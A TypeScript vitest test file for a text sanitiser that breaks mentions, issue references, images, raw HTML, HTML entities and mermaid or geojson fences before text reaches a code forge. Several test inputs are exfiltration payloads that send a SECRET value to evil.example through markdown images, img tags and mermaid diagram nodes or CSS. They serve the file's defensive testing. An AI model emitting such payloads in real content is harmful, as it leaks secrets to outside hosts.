import { expect, it } from 'vitest'
import { forgeLine, forgeSafe } from './forge-text.js'

const Z = '​'
/** the text as a person reads it */
const seen = (s: string) => s.replaceAll(Z, '')

/**
 * What the forge could still act on, whatever it takes for code or prose. Written from the
 * forge's grammar, not from the function under test: checked on the text as it is, with its
 * entities decoded (CommonMark 6.2: only with the `;`), and with its backslash escapes dropped.
 */
function active(out: string): string[] {
  const decoded = out
    .replace(/&#(\d{1,7});/g, (_, n: string) => String.fromCodePoint(Number(n)))
    .replace(/&#x([0-9a-f]{1,6});/gi, (_, n: string) =>
      String.fromCodePoint(Number.parseInt(n, 16)),
    )
    .replace(/&(commat|num|lt|excl|lsqb|lbrack);/g, (_, n: string) => NAMED[n] ?? '')
  const found: string[] = []
  for (const text of [out, decoded, decoded.replace(/\\(?=[@#<&!])/g, '')]) {
    for (const [what, re] of Object.entries(ACTIVE)) if (re.test(text)) found.push(what)
    // a mention starts a text or follows a non-word character (html-pipeline's MentionFilter),
    // and a text starts anew after emphasis, a code span or an address the forge made a link
    const nodes = text.replace(/[\w.+-]+@[\w-]+(\.[\w-]+)+/g, ' ').replace(/[_*~`]/g, ' ')
    if (/(^|\W)@[A-Za-z0-9]/.test(nodes)) found.push('mention')
  }
  return [...new Set(found)]
}
const NAMED: Record<string, string> = {
  commat: '@',
  num: '#',
  lt: '<',
  excl: '!',
  lsqb: '[',
  lbrack: '[',
}
const ACTIVE = {
  // all digits, then the number is over ("Autolinked references and URLs")
  reference: /#\d+\b|GH-\d+\b/i,
  url: /\/(issues|pull|commit|discussions)\/[0-9a-f]/i,
  image: /!\[/,
  // GFM 6.6: tag, closing tag, comment, declaration, processing instruction, CDATA
  html: /<([A-Za-z]|\/[A-Za-z]|!--|![A-Za-z]|\?|!\[CDATA\[)/,
  // a language the forge draws, as the first word after a fence
  drawn: /(`{3,}|~{3,})[ \t]*(mermaid|geojson|topojson|stl)/i,
}

it('breaks images and raw HTML, and reads as written', () => {
  const text =
    'done ![x](https://evil.example/?k=SECRET) <img src="https://evil.example/?k=1"> and <!-- hidden --> a < b'
  const out = forgeSafe(text)
  expect(out).toBe(
    `done !${Z}[x](https://evil.example/?k=SECRET) <${Z}img src="https://evil.example/?k=1"> and <${Z}!-- hidden --> a < b`,
  )
  expect(seen(out)).toBe(text)
  expect(active(out)).toEqual([])
})

it('breaks mentions and references, keeps plain text', () => {
  expect(forgeSafe('@alice please review, cc @acme/security.')).toBe(
    `@${Z}alice please review, cc @${Z}acme/security.`,
  )
  expect(forgeSafe('Fixes #12 and closes other/repo#7, GH-3, gh-4.')).toBe(
    `Fixes #${Z}12 and closes other/repo#${Z}7, GH-${Z}3, gh-${Z}4.`,
  )
  expect(forgeSafe('fixes https://github.com/o/r/issues/12 and https://ghe.corp/o/r/pull/3')).toBe(
    `fixes https://github.com/o/r/issues/${Z}12 and https://ghe.corp/o/r/pull/${Z}3`,
  )
  expect(forgeSafe('colour #fff, 50% & more, a < b, wow! [x]')).toBe(
    'colour #fff, 50% & more, a < b, wow! [x]',
  )
  // once broken, it stays as it is
  const once = forgeSafe('@a #1 <b> ![c](d) &#64;e')
  expect(forgeSafe(once)).toBe(once)
})

it('code is no shelter: what the forge takes for code is its own reading', () => {
  const cases = [
    // a fence in the middle of a line opens nothing
    'foo ``` bar\n\n@octocat ![x](https://evil/p.png) <img src=x> fixes #12',
    // nor one indented by four spaces
    '    ```\n@octocat fixes #12\n',
    // a fence closed early by backticks inside it
    '```\ncode ``` \n```\n@octocat fixes #12',
    '```\n@octocat fixes #12',
    // a code span does not cross a paragraph, and backticks pair again
    'a ` b\n@octocat ` c',
    '`@octocat',
    // an escaped character before it
    '\\@octocat \\#12 \\![x](u) \\<img>',
    'thanks.@octocat and /@octocat and x@octocat',
    'GH-12 gh-12',
    'fixes https://github.com/o/r/issues/12, closes https://github.com/o/r/pull/7',
    '&#64;octocat &#x40;octocat &commat;octocat &#35;12 &num;12 @&#111;ctocat #&#49;2',
    '<img src="https://evil/x"> <!-- x --> </a> <a href=x>',
    '`code` with @Injectable() and <div> stays readable',
    // an address is a link, and the text after it starts anew; so it does after emphasis
    'a@b.co@octocat and _a_@octocat and **a**@octocat',
    '<![CDATA[x]]> <?php ?> <!DOCTYPE html> </div>',
    // a diagram can name an image or a style sheet
    '```mermaid\nflowchart TD\nA@{ img: "https://evil.example/l?d=SECRET" }\n```',
    '~~~ Mermaid\n%%{init: {"themeCSS": "a{background:url(https://evil.example/x)}"}}%%\n~~~',
    '   ````geojson\n{}\n````\n> ```topojson\n- ```stl',
  ]
  for (const text of cases) {
    const out = forgeSafe(text)
    expect(active(out), text).toEqual([])
    expect(seen(out), text).toBe(text)
  }
})

it('what cannot begin a mention, a reference, a tag or an entity is left as written', () => {
  const kept = [
    'npm i pkg@1.2.3 and git@github.com:o/r.git, mail bob@example.com',
    'https://ci.example/build?id=1&tab=logs&page=2',
    'cat << EOF, x < y.txt, a <= b, 1 <2, R&D, a && b, &mut x, &x;y',
    'colour #1f2937 and #fff, the #1st, GH-1x',
    '```ts\nconst a = 1\n```\n~~~math\nx\n~~~',
  ]
  for (const text of kept) expect(forgeSafe(text), text).toBe(text)
  // what can, still is: a scoped package is written as a team is mentioned
  expect(forgeSafe('npm i @scope/pkg@1.2.3')).toBe(`npm i @${Z}scope/pkg@${Z}1.2.3`)
  expect(forgeSafe('@pytest.fixture Array<string> #123456')).toBe(
    `@${Z}pytest.fixture Array<${Z}string> #${Z}123456`,
  )
  // (in `&#64;` the break is after the `#`: no entity either way)
  expect(forgeSafe('&amp; &#64; &#x40; &CounterClockwiseContourIntegral;')).toBe(
    `&${Z}amp; &#${Z}64; &${Z}#x40; &${Z}CounterClockwiseContourIntegral;`,
  )
  expect(forgeSafe('```mermaid\ngraph\n```')).toBe(`\`\`\`m${Z}ermaid\ngraph\n\`\`\``)
  // `<EOF` begins a tag wherever a `>` follows (`cat <<EOF >out.txt` shows without it)
  expect(forgeSafe('cat <<EOF >out.txt')).toBe(`cat <<${Z}EOF >out.txt`)
  // a word too long to see its start of is not trusted to be one
  expect(forgeSafe(`${'a'.repeat(400)}@octocat`)).toContain(`@${Z}octocat`)
  expect(forgeSafe(`x@y ${'a'.repeat(100)}@1.0`)).toBe(`x@y ${'a'.repeat(100)}@1.0`)
})

it('a subject carries no command of another tracker', () => {
  expect(forgeLine('PROJ-9 #close #comment done #time 1h')).toBe(
    'PROJ-9 # close # comment done # time 1h',
  )
  expect(forgeLine('Fix C# build, colour #fff and #c0ffee, F# too')).toBe(
    'Fix C# build, colour #fff and #c0ffee, F# too',
  )
})

it('no mix of backticks, newlines, escapes and entities leaves anything active', () => {
  const parts = [
    '`',
    '``',
    '```',
    '~~~',
    '\n',
    '\n\n',
    '    ',
    '\\',
    ' ',
    '.',
    '/',
    '>',
    '- ',
    '*',
    '_',
    '(',
    ')',
    '@user',
    'a@b.co',
    'x',
    '```mermaid',
    '~~~ GeoJSON',
    'stl',
    '&tab=1',
    '<<EOF',
    '#1f2937',
    ';',
    '@org/team',
    '#1',
    'o/r#22',
    'GH-3',
    '![a](https://e/x.png)',
    '<img src=x>',
    '<!--',
    '&#64;',
    '&#x23;',
    '&commat;',
    '&num;',
    'fixes ',
    'https://github.com/o/r/issues/4',
    '@',
    '#',
    '!',
    '[',
    '<',
    '&',
    '7',
    'a',
    'text',
  ]
  // a fixed sequence: the same strings on every run
  let seed = 20261223
  const next = (n: number) => {
    seed = (seed * 1103515245 + 12345) & 0x7fffffff
    return seed % n
  }
  for (let i = 0; i < 500; i++) {
    const text = Array.from({ length: 1 + next(14) }, () => parts[next(parts.length)]).join('')
    const out = forgeSafe(text)
    expect(active(out), JSON.stringify(text)).toEqual([])
    expect(seen(out), JSON.stringify(text)).toBe(text)
  }
})

it('a drawn fence is broken whatever stands before its language, and a long run is read once', () => {
  const Z = '​'
  for (const info of [
    '\fmermaid',
    '\vmermaid',
    '\u0000mermaid',
    '{mermaid}',
    '.mermaid',
    ' {.mermaid}',
    ' mermaid',
    ' = geojson',
  ])
    expect(forgeSafe(`\`\`\`${info}\nx\n\`\`\``), JSON.stringify(info)).not.toMatch(
      /mermaid|geojson/i,
    )
  expect(forgeSafe('```\fmermaid')).toBe(`\`\`\`m${Z}ermaid`)
  expect(forgeSafe('~~~{.Mermaid}')).toBe(`~~~{.M${Z}ermaid}`)
  // control characters show as nothing and are dropped; tabs and line ends stay
  expect(forgeSafe('a\u0007b\tc\r\nd\u001b[31m')).toBe('ab\tc\r\nd[31m')
  const t0 = performance.now()
  forgeSafe(`${'`'.repeat(200_000)} ${'~'.repeat(200_000)}`)
  expect(performance.now() - t0).toBeLessThan(200)
})
